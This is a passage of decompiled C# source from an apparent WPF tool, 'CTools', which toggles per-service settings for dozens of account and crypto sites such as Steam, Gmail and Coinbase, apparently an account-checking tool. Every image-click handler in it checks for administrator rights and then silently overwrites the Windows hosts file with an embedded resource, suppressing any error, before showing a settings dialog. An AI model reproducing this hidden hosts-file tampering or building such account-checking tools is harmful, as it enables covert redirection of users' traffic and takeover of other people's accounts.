						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_steam.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000056 RID: 86 RVA: 0x000304C8 File Offset: 0x0002E6C8
		private void check_twitch_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Twitch"))
				{
					bool? isChecked = this.check_twitch.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_twitch.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000057 RID: 87 RVA: 0x000305CC File Offset: 0x0002E7CC
		private void check_tiktok_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("TikTok"))
				{
					bool? isChecked = this.check_tiktok.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_tiktok.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000058 RID: 88 RVA: 0x000306D0 File Offset: 0x0002E8D0
		private void check_insta_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Instagram"))
				{
					bool? isChecked = this.check_insta.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_insta.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000059 RID: 89 RVA: 0x000307D4 File Offset: 0x0002E9D4
		private void check_twitter_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Twitter"))
				{
					bool? isChecked = this.check_twitter.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_twitter.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x0600005A RID: 90 RVA: 0x000308D8 File Offset: 0x0002EAD8
		private void check_fb_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Facebook"))
				{
					bool? isChecked = this.check_fb.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_fb.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x0600005B RID: 91 RVA: 0x000309DC File Offset: 0x0002EBDC
		private void check_amazon_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Amazon"))
				{
					bool? isChecked = this.check_amazon.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_amazon.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x0600005C RID: 92 RVA: 0x00030AE0 File Offset: 0x0002ECE0
		private void check_netflix_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Netflix"))
				{
					bool? isChecked = this.check_netflix.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_netflix.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x0600005D RID: 93 RVA: 0x00030BE4 File Offset: 0x0002EDE4
		private void check_wordpress_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("WordPress"))
				{
					bool? isChecked = this.check_wordpress.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_wordpress.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x0600005E RID: 94 RVA: 0x00030CE8 File Offset: 0x0002EEE8
		private void check_gpay_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("GooglePay"))
				{
					bool? isChecked = this.check_gpay.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_gpay.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x0600005F RID: 95 RVA: 0x00030DEC File Offset: 0x0002EFEC
		private void check_ig_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("InstantGaming"))
				{
					bool? isChecked = this.check_ig.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_ig.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000060 RID: 96 RVA: 0x00030EF0 File Offset: 0x0002F0F0
		private void check_funpay_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("FunPay"))
				{
					bool? isChecked = this.check_funpay.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_funpay.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000061 RID: 97 RVA: 0x00030FF4 File Offset: 0x0002F1F4
		private void check_rambler_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Rambler"))
				{
					bool? isChecked = this.check_rambler.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_rambler.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000062 RID: 98 RVA: 0x000310F8 File Offset: 0x0002F2F8
		private void check_yahoo_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Yahoo"))
				{
					bool? isChecked = this.check_yahoo.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_yahoo.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000063 RID: 99 RVA: 0x000311FC File Offset: 0x0002F3FC
		private void check_gmail_Checked(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("Gmail"))
				{
					bool? isChecked = this.check_gmail.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=0;", "check=1;")));
					}
					isChecked = this.check_gmail.IsChecked;
					if (!isChecked.GetValueOrDefault() & isChecked != null)
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllText(this.PathCurrent + "\\Settings.ini", text.Replace(text2, text2.Replace("check=1;", "check=0;")));
					}
				}
			}
		}

		// Token: 0x06000064 RID: 100 RVA: 0x00031300 File Offset: 0x0002F500
		private void Image_MouseLeftButtonDown(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				SteamSettings steamSettings = new SteamSettings();
				steamSettings.ShowDialog();
			}
		}

		// Token: 0x06000065 RID: 101 RVA: 0x00031350 File Offset: 0x0002F550
		private void Image_MouseLeftButtonDown_1(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				RobloxSettings robloxSettings = new RobloxSettings();
				robloxSettings.ShowDialog();
			}
		}

		// Token: 0x06000066 RID: 102 RVA: 0x000313A0 File Offset: 0x0002F5A0
		private void Image_MouseLeftButtonDown_2(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				HumbleSettings humbleSettings = new HumbleSettings();
				humbleSettings.ShowDialog();
			}
		}

		// Token: 0x06000067 RID: 103 RVA: 0x000313F0 File Offset: 0x0002F5F0
		private void Image_MouseLeftButtonDown_3(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				PSNSettings psnsettings = new PSNSettings();
				psnsettings.ShowDialog();
			}
		}

		// Token: 0x06000068 RID: 104 RVA: 0x00031440 File Offset: 0x0002F640
		private void Image_MouseLeftButtonDown_4(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				POESettings poesettings = new POESettings();
				poesettings.ShowDialog();
			}
		}

		// Token: 0x06000069 RID: 105 RVA: 0x00031490 File Offset: 0x0002F690
		private void Image_MouseLeftButtonDown_5(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				GenshinSettings genshinSettings = new GenshinSettings();
				genshinSettings.ShowDialog();
			}
		}

		// Token: 0x0600006A RID: 106 RVA: 0x000314E0 File Offset: 0x0002F6E0
		private void Image_MouseLeftButtonDown_6(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				TarkovSettings tarkovSettings = new TarkovSettings();
				tarkovSettings.ShowDialog();
			}
		}

		// Token: 0x0600006B RID: 107 RVA: 0x00031530 File Offset: 0x0002F730
		private void Image_MouseLeftButtonDown_7(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				FreeBTCSettings freeBTCSettings = new FreeBTCSettings();
				freeBTCSettings.ShowDialog();
			}
		}

		// Token: 0x0600006C RID: 108 RVA: 0x00031580 File Offset: 0x0002F780
		private void Image_MouseLeftButtonDown_8(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				CoinbaseSettings coinbaseSettings = new CoinbaseSettings();
				coinbaseSettings.ShowDialog();
			}
		}

		// Token: 0x0600006D RID: 109 RVA: 0x000315D0 File Offset: 0x0002F7D0
		private void Image_MouseLeftButtonDown_9(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				HitBTCSettings hitBTCSettings = new HitBTCSettings();
				hitBTCSettings.ShowDialog();
			}
		}

		// Token: 0x0600006E RID: 110 RVA: 0x00031620 File Offset: 0x0002F820
		private void Image_MouseLeftButtonDown_10(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				KuCoinSettings kuCoinSettings = new KuCoinSettings();
				kuCoinSettings.ShowDialog();
			}
		}

		// Token: 0x0600006F RID: 111 RVA: 0x00031670 File Offset: 0x0002F870
		private void Image_MouseLeftButtonDown_11(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				KryptexSettings kryptexSettings = new KryptexSettings();
				kryptexSettings.ShowDialog();
			}
		}

		// Token: 0x06000070 RID: 112 RVA: 0x000316C0 File Offset: 0x0002F8C0
		private void Image_MouseLeftButtonDown_12(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				PoloniexSettings poloniexSettings = new PoloniexSettings();
				poloniexSettings.ShowDialog();
			}
		}

		// Token: 0x06000071 RID: 113 RVA: 0x00031710 File Offset: 0x0002F910
		private void Image_MouseLeftButtonDown_13(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				YoutubeSettings youtubeSettings = new YoutubeSettings();
				youtubeSettings.ShowDialog();
			}
		}

		// Token: 0x06000072 RID: 114 RVA: 0x00031760 File Offset: 0x0002F960
		private void Image_MouseLeftButtonDown_14(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				TwitchSettings twitchSettings = new TwitchSettings();
				twitchSettings.ShowDialog();
			}
		}

		// Token: 0x06000073 RID: 115 RVA: 0x000317B0 File Offset: 0x0002F9B0
		private void Image_MouseLeftButtonDown_15(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				TikTokSettings tikTokSettings = new TikTokSettings();
				tikTokSettings.ShowDialog();
			}
		}

		// Token: 0x06000074 RID: 116 RVA: 0x00031800 File Offset: 0x0002FA00
		private void Image_MouseLeftButtonDown_16(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				InstagramSettings instagramSettings = new InstagramSettings();
				instagramSettings.ShowDialog();
			}
		}

		// Token: 0x06000075 RID: 117 RVA: 0x00031850 File Offset: 0x0002FA50
		private void Image_MouseLeftButtonDown_17(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				TwitterSettings twitterSettings = new TwitterSettings();
				twitterSettings.ShowDialog();
			}
		}

		// Token: 0x06000076 RID: 118 RVA: 0x000318A0 File Offset: 0x0002FAA0
		private void Image_MouseLeftButtonDown_18(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				FacebookSettings facebookSettings = new FacebookSettings();
				facebookSettings.ShowDialog();
			}
		}

		// Token: 0x06000077 RID: 119 RVA: 0x000318F0 File Offset: 0x0002FAF0
		private void Image_MouseLeftButtonDown_19(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				AmazonSettings amazonSettings = new AmazonSettings();
				amazonSettings.ShowDialog();
			}
		}

		// Token: 0x06000078 RID: 120 RVA: 0x00031940 File Offset: 0x0002FB40
		private void Image_MouseLeftButtonDown_20(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				NetflixSettings netflixSettings = new NetflixSettings();
				netflixSettings.ShowDialog();
			}
		}

		// Token: 0x06000079 RID: 121 RVA: 0x00031990 File Offset: 0x0002FB90
		private void Image_MouseLeftButtonDown_21(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				WordPressSettings wordPressSettings = new WordPressSettings();
				wordPressSettings.ShowDialog();
			}
		}

		// Token: 0x0600007A RID: 122 RVA: 0x000319E0 File Offset: 0x0002FBE0
		private void Image_MouseLeftButtonDown_22(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				GooglePaySettings googlePaySettings = new GooglePaySettings();
				googlePaySettings.ShowDialog();
			}
		}

		// Token: 0x0600007B RID: 123 RVA: 0x00031A30 File Offset: 0x0002FC30
		private void Image_MouseLeftButtonDown_23(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				InstantGamingSettings instantGamingSettings = new InstantGamingSettings();
				instantGamingSettings.ShowDialog();
			}
		}

		// Token: 0x0600007C RID: 124 RVA: 0x00031A80 File Offset: 0x0002FC80
		private void Image_MouseLeftButtonDown_24(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				FunPaySettings funPaySettings = new FunPaySettings();
				funPaySettings.ShowDialog();
			}
		}

		// Token: 0x0600007D RID: 125 RVA: 0x00031AD0 File Offset: 0x0002FCD0
		private void Image_MouseLeftButtonDown_25(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				RamblerSettings ramblerSettings = new RamblerSettings();
				ramblerSettings.ShowDialog();
			}
		}

		// Token: 0x0600007E RID: 126 RVA: 0x00031B20 File Offset: 0x0002FD20
		private void Image_MouseLeftButtonDown_26(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				YahooSettings yahooSettings = new YahooSettings();
				yahooSettings.ShowDialog();
			}
		}

		// Token: 0x0600007F RID: 127 RVA: 0x00031B70 File Offset: 0x0002FD70
		private void Image_MouseLeftButtonDown_27(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				GmailSettings gmailSettings = new GmailSettings();
				gmailSettings.ShowDialog();
			}
		}

		// Token: 0x06000080 RID: 128 RVA: 0x0000206E File Offset: 0x0000026E
		private void textBox11_TextChanged(object sender, TextChangedEventArgs e)
		{
			this.textBox11.ScrollToEnd();
		}

		// Token: 0x06000081 RID: 129 RVA: 0x00031BC0 File Offset: 0x0002FDC0
		private void Image_MouseLeftButtonDown_28(object sender, MouseButtonEventArgs e)
		{
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					try
					{
						Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
					}
					catch
					{
					}
				}
				BuffSettings buffSettings = new BuffSettings();
				buffSettings.ShowDialog();
			}
		}

		// Token: 0x06000082 RID: 130 RVA: 0x00031C10 File Offset: 0x0002FE10
		private void check_buff_Click(object sender, RoutedEventArgs e)
		{
			string[] array = Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini");
			string text = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
			foreach (string text2 in array)
			{
				if (text2.Contains("BUFF163"))
				{
					bool? isChecked = this.check_buff.IsChecked;
					if (isChecked.GetValueOrDefault() & isChecked != null)
					{
